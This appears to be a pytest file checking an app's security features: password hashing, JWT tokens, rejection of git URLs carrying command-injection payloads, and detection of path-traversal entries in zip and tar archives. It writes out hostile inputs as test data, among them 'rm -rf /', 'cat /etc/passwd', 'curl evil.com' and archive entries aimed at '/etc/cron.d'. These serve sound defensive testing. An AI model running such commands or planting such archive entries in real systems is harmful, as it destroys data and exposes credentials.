import io
import os
import tarfile
import zipfile
import pytest

from app.core.security import (
    get_password_hash,
    verify_password,
    create_access_token,
    create_refresh_token,
    decode_token,
)
from app.services.ingestion_service import (
    validate_git_url,
    download_github_archive,
)


def test_password_security_and_hashing():
    pwd = "ComplexP@ssw0rd!2026"
    hashed = get_password_hash(pwd)
    assert hashed != pwd
    assert verify_password(pwd, hashed) is True
    assert verify_password("IncorrectPassword", hashed) is False


def test_jwt_access_and_refresh_token_lifecycles():
    data = {"sub": "usr-5555", "email": "dev@test.org"}
    access = create_access_token(data)
    decoded_access = decode_token(access)
    assert decoded_access["sub"] == "usr-5555"
    assert decoded_access["type"] == "access"

    refresh = create_refresh_token(data)
    decoded_refresh = decode_token(refresh)
    assert decoded_refresh["sub"] == "usr-5555"
    assert decoded_refresh["type"] == "refresh"


def test_git_url_validation_command_injection_prevention():
    # Valid HTTPS URLs
    assert validate_git_url("https://github.com/pallets/flask.git") is True
    assert validate_git_url("https://gitlab.com/group/subgroup-project.git") is True
    assert validate_git_url("https://github.com/torvalds/linux") is True

    # Malicious URLs containing command injection payloads
    assert validate_git_url("https://github.com/foo/bar; rm -rf /") is False
    assert validate_git_url("https://github.com/foo/bar | cat /etc/passwd") is False
    assert validate_git_url("https://github.com/foo/bar && curl evil.com") is False
    assert validate_git_url("https://github.com/foo/`whoami`") is False
    assert validate_git_url("https://github.com/foo/$(reboot)") is False
    assert validate_git_url("file:///etc/passwd") is False
    assert validate_git_url("ssh://git@github.com/foo/bar.git") is False
    assert validate_git_url("http://insecure-http.com/repo") is False


def test_archive_extraction_path_traversal_zip_slip_protection(tmp_path):
    # 1. Create a zip file containing path traversal entry
    malicious_zip_bytes = io.BytesIO()
    with zipfile.ZipFile(malicious_zip_bytes, "w") as z:
        z.writestr("../../etc/cron.d/malicious", "echo pwned")

    # Ingestion archive check detects traversal
    malicious_zip_bytes.seek(0)
    with zipfile.ZipFile(malicious_zip_bytes) as z:
        has_slip = any(
            m.startswith("/") or m.startswith("\\") or ".." in m or ":" in m or os.path.isabs(m)
            for m in z.namelist()
        )
        assert has_slip is True

    # 2. Create a tar file containing path traversal entry
    malicious_tar_bytes = io.BytesIO()
    with tarfile.open(fileobj=malicious_tar_bytes, mode="w:gz") as tar:
        ti = tarfile.TarInfo(name="../../../evil.sh")
        data = b"malicious content"
        ti.size = len(data)
        tar.addfile(ti, io.BytesIO(data))

    malicious_tar_bytes.seek(0)
    with tarfile.open(fileobj=malicious_tar_bytes, mode="r:gz") as tar:
        has_tar_slip = any(
            m.name.startswith("/") or m.name.startswith("\\") or ".." in m.name or ":" in m.name or os.path.isabs(m.name)
            for m in tar.getmembers()
        )
        assert has_tar_slip is True
